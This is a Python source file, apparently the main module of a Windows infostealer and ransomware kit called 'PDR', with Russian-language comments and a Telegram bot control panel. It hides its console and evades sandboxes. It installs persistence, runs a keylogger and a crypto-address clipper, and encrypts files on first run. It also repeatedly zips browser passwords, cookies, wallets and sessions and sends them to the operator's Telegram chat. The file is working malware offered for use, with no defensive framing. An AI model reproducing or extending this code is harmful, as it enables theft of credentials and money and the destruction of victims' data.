import os
import sys
import json
import time
import shutil
import random
import zipfile
import threading
import traceback
import ctypes
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))

if sys.platform == "win32":
    try:
        hwnd = ctypes.windll.kernel32.GetConsoleWindow()
        if hwnd:
            ctypes.windll.user32.ShowWindow(hwnd, 0)
    except Exception:
        pass

LOG_PATH = Path(os.getenv("TEMP", "C:\\Windows\\Temp")) / "pdr_runtime.log"

def log(msg: str):
    try:
        with open(LOG_PATH, "a", encoding="utf-8") as f:
            f.write(f"[{time.strftime('%Y-%m-%d %H:%M:%S')}] {msg}\n")
    except Exception:
        pass

def log_exc(prefix: str):
    log(prefix + "\n" + traceback.format_exc())

ROOT = Path(__file__).resolve().parent

def load_config() -> dict:
    candidates = [
        ROOT / "config.json",
        Path(getattr(sys, "_MEIPASS", ROOT)) / "config.json",
        Path(sys.executable).resolve().parent / "config.json",
    ]
    for p in candidates:
        try:
            if p.exists():
                cfg = json.loads(p.read_text(encoding="utf-8"))
                log(f"config loaded from {p}")
                return cfg
        except Exception:
            log_exc(f"config read failed at {p}")
    log("FATAL: config.json not found anywhere")
    raise FileNotFoundError("config.json")

CONFIG = load_config()

BOT_TOKEN  = CONFIG.get("bot_token", "")
ADMIN_ID   = int(CONFIG.get("admin_id", 0) or 0)
C2_CHAT_ID = int(CONFIG.get("c2_chat_id") or ADMIN_ID)
INTERVAL   = int(CONFIG.get("collection_interval_min", 15)) * 60
MAX_MB     = int(CONFIG.get("exfil_max_mb", 49))
WORK       = Path(os.getenv("TEMP", "C:\\Windows\\Temp")) / f"pdr_{os.getpid()}"

_TOPIC_CACHE: dict = {}
_STOP_EVENT = threading.Event()   # ← «стоп сейчас»
_STEALER_LOCK = threading.Lock()
_BOT_INSTANCE = {"bot": None, "state": {}}

try:
    from core.sysinfo import sysinfo
    from core.stealth import is_sandboxed, sleep_jitter, hide_dir
    from core.crypto import aes_encrypt
    from core.exfil import send_zip
    from modules import browsers, wallets, grabber, clipper, keylogger, persistence, ransomware
    log("all core/module imports ok")
except Exception:
    log_exc("FATAL: import failed")
    raise

def _zip_dir(zip_path: Path, src: Path):
    with zipfile.ZipFile(zip_path, "w", zipfile.ZIP_DEFLATED) as zf:
        for f in src.rglob("*"):
            if f.is_file():
                zf.write(f, f.relative_to(src))

def _build_current_snapshot() -> Path:
    """Собирает ВСЁ прямо сейчас в txt+zip и возвращает путь к zip."""
    snap_dir = WORK / f"snap_{int(time.time())}"
    snap_dir.mkdir(parents=True, exist_ok=True)
    info = sysinfo()

    # system.txt
    (snap_dir / "system.txt").write_text(
        "\n".join(f"{k}: {v}" for k, v in info.items()), encoding="utf-8"
    )

    # browsers → txt
    try:
        br = browsers.collect()
        txt = []
        for fork, profiles in br.get("chromium", {}).items():
            for prof, data in profiles.items():
                txt.append(f"=== {fork} / {prof} ===")
                for login in data.get("logins", []):
                    txt.append(f"URL: {login.get('url')}\nUSER: {login.get('username')}\nPASS: {login.get('password')}\n")
                for cookie in data.get("cookies", []):
                    txt.append(f"COOKIE: {cookie.get('host')} | {cookie.get('name')}={cookie.get('value')}")
                txt.append("")
        for fork, profiles in br.get("firefox", {}).items():
            for prof, data in profiles.items():
                txt.append(f"=== {fork} / {prof} ===")
                for login in data.get("logins", []):
                    txt.append(f"URL: {login.get('hostname')}\nUSER: {login.get('username')}\nPASS: {login.get('password')}\n")
                txt.append("")
        (snap_dir / "browsers.txt").write_text("\n".join(txt), encoding="utf-8")
    except Exception:
        log_exc("snapshot browsers")

    # wallets / grabber / keylog → сырые файлы в папки
    try:
        wallets.collect(snap_dir / "wallets")
    except Exception:
        log_exc("snapshot wallets")
    try:
        grabber.collect(snap_dir / "sessions")
    except Exception:
        log_exc("snapshot grabber")

    # keylog
    try:
        kl = WORK / "keylog.txt"
        if kl.exists():
            shutil.copy2(kl, snap_dir / "keylog.txt")
    except Exception:
        pass

    zip_path = WORK / f"snap_{int(time.time())}.zip"
    _zip_dir(zip_path, snap_dir)
    shutil.rmtree(snap_dir, ignore_errors=True)
    return zip_path

def stealer_loop():
    log("stealer_loop started")
    sleep_jitter(3, 8)
    first = True
    while True:
        try:
            if _STOP_EVENT.is_set():
                _STOP_EVENT.clear()
                log("stop requested — immediate snapshot")
                snap = _build_current_snapshot()
                if snap.exists():
                    send_zip(BOT_TOKEN, C2_CHAT_ID, sysinfo()["hostname"], snap, MAX_MB, cache=_TOPIC_CACHE)
                    snap.unlink(missing_ok=True)
                log("snapshot sent")

            if not first:
                shutil.rmtree(WORK, ignore_errors=True)
            first = False
            zip_path = _build_current_snapshot()
            if zip_path and zip_path.exists():
                log(f"collected zip: {zip_path} ({zip_path.stat().st_size} bytes)")
                send_zip(BOT_TOKEN, C2_CHAT_ID, sysinfo()["hostname"], zip_path, MAX_MB, cache=_TOPIC_CACHE)
                zip_path.unlink(missing_ok=True)
            shutil.rmtree(WORK, ignore_errors=True)
        except Exception:
            log_exc("stealer_loop iteration")
        time.sleep(INTERVAL + random.randint(0, 120))

def bot_thread():
    log("bot_thread starting")
    try:
        import telebot
        from telebot import types
    except Exception:
        log_exc("telebot import failed — bot disabled")
        return

    if not BOT_TOKEN or ":" not in BOT_TOKEN:
        log("FATAL: bad BOT_TOKEN, bot disabled")
        return
    if not ADMIN_ID:
        log("FATAL: bad ADMIN_ID, bot disabled")
        return

    try:
        bot = telebot.TeleBot(BOT_TOKEN, parse_mode="HTML")
        me = bot.get_me()
        log(f"bot authorized as @{me.username}")
    except Exception:
        log_exc("bot.get_me failed")
        return

    _BOT_INSTANCE["bot"] = bot

    STATE = {
        "clipper":      bool(CONFIG.get("clipper", {}).get("enabled")),
        "keylogger":    True,
        "ransom":       bool(CONFIG.get("ransom", {}).get("enabled")),
        "collection":   True,
        "interval_min": INTERVAL // 60,
        "addresses":    CONFIG.get("clipper", {}).get("addresses", {}),
        "victims":      {},
        "last_zip":     None,
    }
    _BOT_INSTANCE["state"] = STATE

    def is_admin(msg):
        return msg.from_user and msg.from_user.id == ADMIN_ID

    def main_menu():
        kb = types.InlineKeyboardMarkup(row_width=2)
        kb.add(
            types.InlineKeyboardButton("🟢 Статус", callback_data="status"),
            types.InlineKeyboardButton("👥 Жертвы", callback_data="victims"),
        )
        kb.add(
            types.InlineKeyboardButton(f"📦 Сбор: {'ON' if STATE['collection'] else 'OFF'}", callback_data="toggle_collection"),
            types.InlineKeyboardButton(f"📝 Кейлоггер: {'ON' if STATE['keylogger'] else 'OFF'}", callback_data="toggle_keylogger"),
        )
        kb.add(
            types.InlineKeyboardButton(f"💰 Клиппер: {'ON' if STATE['clipper'] else 'OFF'}", callback_data="toggle_clipper"),
            types.InlineKeyboardButton(f"🔒 Шифр: {'ON' if STATE['ransom'] else 'OFF'}", callback_data="toggle_ransom"),
        )
        kb.add(
            types.InlineKeyboardButton("⚡️ Стоп сейчас", callback_data="stop_now"),
            types.InlineKeyboardButton("🔐 Зашифровать всё", callback_data="lock_now"),
        )
        kb.add(
            types.InlineKeyboardButton("⚙️ Интервал", callback_data="interval_menu"),
            types.InlineKeyboardButton("💳 Адреса", callback_data="addresses"),
        )
        return kb

    def back_menu():
        kb = types.InlineKeyboardMarkup()
        kb.add(types.InlineKeyboardButton("⬅️ Назад", callback_data="menu"))
        return kb

    @bot.message_handler(commands=["start"])
    def cmd_start(msg):
        if not is_admin(msg):
            bot.reply_to(msg, "⛔")
            return
        bot.send_message(msg.chat.id,
            f"<b>PDR C2</b>\nжертв: <b>{len(STATE['victims'])}</b>",
            reply_markup=main_menu())

    @bot.callback_query_handler(func=lambda c: c.data == "menu")
    def cb_menu(c):
        bot.edit_message_text("выбери действие:", c.message.chat.id,
            c.message.message_id, reply_markup=main_menu())

    @bot.callback_query_handler(func=lambda c: c.data == "status")
    def cb_status(c):
        txt = (f"<b>СТАТУС</b>\n"
               f"📦 сбор: {'ON' if STATE['collection'] else 'OFF'}\n"
               f"⏱ интервал: {STATE['interval_min']} мин\n"
               f"📝 кейлоггер: {'ON' if STATE['keylogger'] else 'OFF'}\n"
               f"💰 клиппер: {'ON' if STATE['clipper'] else 'OFF'}\n"
               f"🔒 шифр: {'ON' if STATE['ransom'] else 'OFF'}\n"
               f"👥 жертв: {len(STATE['victims'])}")
        bot.edit_message_text(txt, c.message.chat.id,
            c.message.message_id, reply_markup=back_menu())

    @bot.callback_query_handler(func=lambda c: c.data == "stop_now")
    def cb_stop_now(c):
        bot.answer_callback_query(c.id, "собираю всё прямо сейчас…")
        _STOP_EVENT.set()
        bot.send_message(c.message.chat.id, "⚡️ сбор запущен, жди zip через 5-30 сек")

    @bot.callback_query_handler(func=lambda c: c.data == "lock_now")
    def cb_lock_now(c):
        bot.answer_callback_query(c.id, "запускаю винлокер…")
        def _do():
            try:
                from Crypto.Random import get_random_bytes
                master = get_random_bytes(32)
                (WORK / ".master").write_bytes(aes_encrypt(master))
                password = CONFIG.get("ransom", {}).get("password", "")
                stats = ransomware.run(
                    master, sysinfo()["hostname"],
                    f"pdr_{BOT_TOKEN.split(':')[0]}_bot",
                    WORK, password=password,
                )
                _BOT_INSTANCE["bot"].send_message(
                    c.message.chat.id,
                    f"✅ зашифровано: {stats['encrypted']} файлов\n"
                    f"пропущено: {stats['skipped']}",
                )
            except Exception as e:
                _BOT_INSTANCE["bot"].send_message(c.message.chat.id, f"⚠️ ошибка: {e}")
        threading.Thread(target=_do, daemon=True).start()

    @bot.callback_query_handler(func=lambda c: c.data == "victims")
    def cb_victims(c):
        if not STATE["victims"]:
            bot.edit_message_text("жертв пока нет.", c.message.chat.id,
                c.message.message_id, reply_markup=back_menu())
            return
        kb = types.InlineKeyboardMarkup(row_width=1)
        for name, info in STATE["victims"].items():
            kb.add(types.InlineKeyboardButton(
                f"{name}", callback_data=f"victim_{name}"))
        kb.add(types.InlineKeyboardButton("⬅️ Назад", callback_data="menu"))
        bot.edit_message_text(f"<b>Жертвы ({len(STATE['victims'])})</b>",
            c.message.chat.id, c.message.message_id, reply_markup=kb)

    @bot.callback_query_handler(func=lambda c: c.data.startswith("victim_"))
    def cb_victim(c):
        name = c.data.split("_", 1)[1]
        info = STATE["victims"].get(name, {})
        kb = types.InlineKeyboardMarkup(row_width=2)
        kb.add(
            types.InlineKeyboardButton("🔓 Расшифровать", callback_data=f"decrypt_{name}"),
            types.InlineKeyboardButton("🗑 Удалить", callback_data=f"drop_{name}"),
        )
        kb.add(types.InlineKeyboardButton("⬅️ Назад", callback_data="victims"))
        bot.edit_message_text(
            f"<b>{name}</b>\nuser: {info.get('username','?')}\nos: {info.get('os','?')}",
            c.message.chat.id, c.message.message_id, reply_markup=kb)

    @bot.callback_query_handler(func=lambda c: c.data.startswith("toggle_"))
    def cb_toggle(c):
        k = c.data[len("toggle_"):]
        if k in STATE and isinstance(STATE[k], bool):
            STATE[k] = not STATE[k]
        bot.edit_message_text("обновлено.", c.message.chat.id,
            c.message.message_id, reply_markup=main_menu())

    @bot.callback_query_handler(func=lambda c: c.data == "interval_menu")
    def cb_int(c):
        kb = types.InlineKeyboardMarkup(row_width=4)
        for m in (1, 5, 15, 30, 60, 120, 240):
            kb.add(types.InlineKeyboardButton(f"{m}м", callback_data=f"set_interval_{m}"))
        kb.add(types.InlineKeyboardButton("⬅️ Назад", callback_data="menu"))
        bot.edit_message_text("интервал:", c.message.chat.id,
            c.message.message_id, reply_markup=kb)

    @bot.callback_query_handler(func=lambda c: c.data.startswith("set_interval_"))
    def cb_set_int(c):
        STATE["interval_min"] = int(c.data.split("_")[-1])
        bot.edit_message_text(f"интервал = {STATE['interval_min']} мин",
            c.message.chat.id, c.message.message_id, reply_markup=main_menu())

    @bot.callback_query_handler(func=lambda c: c.data == "addresses")
    def cb_addr(c):
        lines = "\n".join(f"<code>{k}</code>: {v}" for k, v in STATE["addresses"].items())
        kb = types.InlineKeyboardMarkup(row_width=2)
        for chain in STATE["addresses"]:
            kb.add(types.InlineKeyboardButton(f"✏️ {chain}", callback_data=f"edit_addr_{chain}"))
        kb.add(types.InlineKeyboardButton("⬅️ Назад", callback_data="menu"))
        bot.edit_message_text(f"<b>Адреса</b>\n{lines}",
            c.message.chat.id, c.message.message_id, reply_markup=kb)

    @bot.callback_query_handler(func=lambda c: c.data.startswith("edit_addr_"))
    def cb_edit(c):
        chain = c.data[len("edit_addr_"):]
        msg = bot.send_message(c.message.chat.id,
            f"новый адрес для <b>{chain}</b>:", reply_markup=types.ForceReply())
        bot.register_next_step_handler(msg, lambda m: _set_addr(m, chain))

    def _set_addr(m, chain):
        if not is_admin(m):
            return
        STATE["addresses"][chain] = m.text.strip()
        bot.reply_to(m, f"✅ {chain} = {STATE['addresses'][chain]}", reply_markup=main_menu())

    @bot.callback_query_handler(func=lambda c: c.data.startswith("decrypt_"))
    def cb_dec(c):
        bot.answer_callback_query(c.id, "нужен локальный запуск на жертве")

    @bot.callback_query_handler(func=lambda c: c.data.startswith("drop_"))
    def cb_drop(c):
        STATE["victims"].pop(c.data[len("drop_"):], None)
        bot.edit_message_text("удалён", c.message.chat.id,
            c.message.message_id, reply_markup=main_menu())

    @bot.message_handler(content_types=["document"])
    def on_doc(msg):
        import re
        hostname = None
        if msg.caption:
            m = re.search(r"hwid=([A-Za-z0-9\-_]+)", msg.caption)
            if m:
                hostname = m.group(1)
        if hostname:
            STATE["victims"].setdefault(hostname, {
                "username": "?", "os": "?",
                "time": time.strftime("%Y-%m-%d %H:%M:%S"),
            })
        try:
            bot.forward_message(ADMIN_ID, msg.chat.id, msg.message_id)
        except Exception:
            log_exc("forward_message")

    while True:
        try:
            log("bot polling start")
            bot.infinity_polling(timeout=30, long_polling_timeout=30)
        except Exception:
            log_exc("polling crashed — restart in 10s")
            time.sleep(10)

def start_persistent_modules():
    if CONFIG.get("clipper", {}).get("enabled"):
        try:
            clipper.Clipper(CONFIG["clipper"]["addresses"]).start()
            log("clipper started")
        except Exception:
            log_exc("clipper")
    try:
        keylogger.Keylogger(WORK / "keylog.txt").start()
        log("keylogger started")
    except Exception:
        log_exc("keylogger")

def start_ransomware():
    if not CONFIG.get("ransom", {}).get("enabled"):
        log("ransomware disabled in config")
        return
    try:
        from Crypto.Random import get_random_bytes
        master = get_random_bytes(32)
        (WORK / ".master").write_bytes(aes_encrypt(master))
        username = BOT_TOKEN.split(":")[0]
        password = CONFIG.get("ransom", {}).get("password", "")
        stats = ransomware.run(
            master, sysinfo()["hostname"],
            f"pdr_{username}_bot",
            WORK, password=password,
        )
        log(f"ransomware executed: {stats}")
    except Exception:
        log_exc("ransomware")

def main():
    log("=== pdr.exe started ===")
    log(f"python={sys.version} frozen={getattr(sys,'frozen',False)}")

    if is_sandboxed():
        log("sandbox detected — exit")
        sys.exit(0)

    try:
        WORK.mkdir(parents=True, exist_ok=True)
        hide_dir(str(WORK))
        log(f"WORK={WORK}")
    except Exception:
        log_exc("WORK setup")

    try:
        persistence.install_all()
        log("persistence installed")
    except Exception:
        log_exc("persistence")

    start_persistent_modules()

    marker = Path(os.getenv("LOCALAPPDATA", "C:\\")) / ".pdr_done"
    if not marker.exists():
        start_ransomware()
        try:
            marker.write_text("1")
        except Exception:
            pass

    threading.Thread(target=bot_thread, daemon=True).start()
    stealer_loop()

if __name__ == "__main__":
    try:
        main()
    except Exception:
        log_exc("FATAL main")
        raise
